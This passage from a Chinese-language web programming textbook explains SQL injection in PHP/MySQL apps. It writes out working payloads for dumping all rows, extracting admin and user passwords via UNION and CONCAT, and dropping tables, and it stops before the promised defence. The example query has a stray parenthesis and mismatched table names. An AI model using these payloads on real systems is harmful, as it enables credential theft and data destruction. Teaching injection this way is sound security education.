

## 暴露数据

让我们像攻击者一样思考。无论我们将什么作为电影名称输入，都会直接粘贴到查询的那部分中。我们不仅可以使用一个 ' 单引号来结束正在插入的名称字符串，还可以添加其他 SQL 语法来调整查询匹配哪些行。假设我们提供以下奇怪的输入。请注意开头的 ' 单引号以及结尾处缺少单引号。

```
' OR '1'='1
```

生成的查询如示例 15.22 所示。此查询的 WHERE 子句现在对每一行都为真，因此会导致页面上显示每部电影。因此，生成的网页现在可能会在屏幕上列出数据库中的每一部电影。哎呀。

```
"SELECT year FROM movies WHERE name='' OR '1'='1'"
```

## 示例 15.22 匹配所有行的不当查询

如果我们的数据只是电影信息，暴露表数据可能不会造成很大损害。但假设我们的网站还有一个名为 users 的表，用于管理包含密码和信用卡号码或其他敏感信息的用户账户。列出整个数据库表造成的损害可能非常巨大。幸运的是，此示例不查询 users 表，因此该数据是安全的。真的吗？

SQL 注入的威力允许我们修改查询，超出其原本打算影响的表。首先，我们需要了解一个新的 SQL 运算符：UNION。二元运算符 UNION 可以放置在两个返回相同列数的 SQL 查询之间。它的功能是将第一个查询的结果集与第二个查询的结果集连接起来，生成合并结果。其一般语法如示例 15.23 所示。

```
first SQL query UNION second SQL query
```

## 示例 15.23 SQL UNION 语句的语法模板

UNION 的演示如示例 15.24 所示。该示例只是一个非常简单的用法，它将两个各返回一部电影的查询连接成一个显示两部电影的结果。

```
mysql> SELECT name, year
-> FROM movies
-> WHERE name = 'Hitchhiker\'s Guide to the Galaxy, The'
-> UNION
-> SELECT name, year
-> FROM movies
-> WHERE name = 'Monty Python and the Holy Grail';
```

| 名称 | 年份 |
| :--- | :--- |
| 银河系搭车客指南 | 2005 |
| 蒙蒂·派森与圣杯 | 1975 |

2 行记录 (0.00 秒)

## 示例 15.24 SQL UNION 查询

作为攻击者，我们如何利用 SQL UNION 功能？假设我们希望管理员能够登录并编辑电影信息，因此数据库还包含一个 users 表，其中包含 username 和 password 字段。鉴于此，请考虑以下输入：

```
' UNION SELECT password FROM users WHERE username='admin
```

生成的总体查询如示例 15.25 所示。显示给攻击者浏览器的生成页面将包含管理员的密码。

```
"SELECT year FROM movies WHERE name='' UNION SELECT password FROM users WHERE username='admin'"
```

## 示例 15.25 使用 UNION 暴露用户密码的查询

因为我们的 PHP 代码假设用户输入中没有单引号，所以我们易受会泄露用户密码的攻击。这是一个大问题。

## 修改或销毁数据

精明的攻击者可以做比列出数据更糟糕的事情。具体来说，攻击者可以随意更改数据。有用于修改行和表的 SQL 语句，例如 UPDATE、INSERT、ALTER TABLE 和 DROP TABLE。一个简单而恶意的做法是删除我们网站的所有数据。以下输入正好做到了这一点：

```
'; DROP TABLE movies; --
```

此输入生成的代码如示例 15.26 所示。查询包含一个分号来终止初始 SELECT 查询，然后有一个单独的 DROP TABLE 查询，指示数据库完全从数据库中删除 movies 表。输入末尾的一对连字符 -- 是 SQL 开始注释的语法。注释的存在是为了确保查询末尾可能存在的任何剩余 SQL 都会被注释掉。这有助于攻击者确保插入的输入在执行查询时不会导致任何语法错误。

```
$rows = $db->query("SELECT year FROM movies WHERE name=''; DROP TABLE movies; --");
```

## 示例 15.26 删除数据库表的恶意查询

怀疑论者可能会说，攻击者在制作这些示例时不会知道我们所知道的一些事情。攻击者可能无法访问我们的 PHP 代码，那么攻击者如何知道我们的数据库表名，例如 users 或 movies？攻击者会知道管理员账户的用户名是 admin 吗？在实践中，这并不重要。攻击者可以尝试许多名称和 ID 的组合，直到发现一个有效的组合。由于攻击者通常运行特殊软件来辅助他们，尝试许多组合通常是自动化的，并且执行起来花费的时间很少。重命名表或账户不足以防范决心坚定的攻击者。

## 15.4.2 防御 SQL 注入

要了解如何保护网站免受 SQL 注入攻击，让我们看一个更具体的示例。在冒险推荐器案例研究中，我们构建了一个应用程序，根据用户的内容和语言偏好推荐要访问的国家。不幸的是，此应用程序的代码易受 SQL 注入攻击。让我们找到、利用，然后修复此漏洞。

## 冒险推荐器中的漏洞

查看此代码中使用的每个 SQL 查询，并确定哪些直接包含用户输入。这样的一个查询如示例 15.27 所示。此代码接受两个用户输入：一个名为 languages 的语言列表和一个名为 continent 的大洲名称。两者都直接传递到查询中，两者都可能被用于攻击。

```
$languages = "'" . implode("', '", $_POST["languages"]) . "'";
$countries_query = "SELECT DISTINCT c.name
FROM countries c
JOIN languages l ON c.code = l.country_code
WHERE c.continent = '" . $_POST["continent"] . "'
AND l.language IN ($languages)
AND l.official = 'T'
AND ((c.gnp * 1000000) / c.population) < 10000
OR c.life_expectancy < 70)
ORDER BY c.name";
$rows = perform_query($countries_query);
```

## 示例 15.27 包含用户输入的 SQL 查询

让我们为 continent 参数设计一个输入，导致页面泄露私密信息。假设同一数据库中有一个名为 users 的表，包含 username 和 password 列，我们想使用 SQL 注入从该表中提取所有用户名和密码。然后，我们可以对 $_POST["continent"] 使用以下输入（为可读性插入了换行符，但实际传递的值中不需要存在）。

```
UNION SELECT CONCAT(username, ' ', password) FROM users
UNION SELECT DISTINCT c.name
FROM Countries c
JOIN CountriesLanguages cl ON c.code = cl.country_code
WHERE c.continent = '
```

该攻击利用了名为 CONCAT 的 SQL 运算符，该运算符连接字符串。我们使用它将用户名和密码合并为单个列，以便我们可以正确地将两个查询合并在一起（它们需要具有相同数量的列）。

此输入插入到原始查询中后，会生成示例 15.28 中所示的查询。插入的 SQL 命令做三件事：完成已指定的查询部分，使其处于可以添加另一个查询的状态；添加 UNION SELECT 以访问私密数据；以及添加另一个 UNION SELECT，使查询处于原始查询末尾仍然是有效 SQL 的状态。当提交此输入时，我们会得到一个显示用户名和密码的页面。

```
SELECT DISTINCT c.name
FROM Countries c
JOIN CountriesLanguages cl ON c.code = cl.country_code
WHERE c.continent = ''
UNION SELECT CONCAT(username, ' ', password) FROM users
UNION SELECT DISTINCT c.name
FROM Countries c
JOIN CountriesLanguages cl ON c.code = cl.country_code
WHERE c.continent = '
AND cl.language IN ("languages")
AND ((c.gnp * 1000000) / c.population) < 10000
OR c.life_expectancy < 70)
ORDER BY name
```

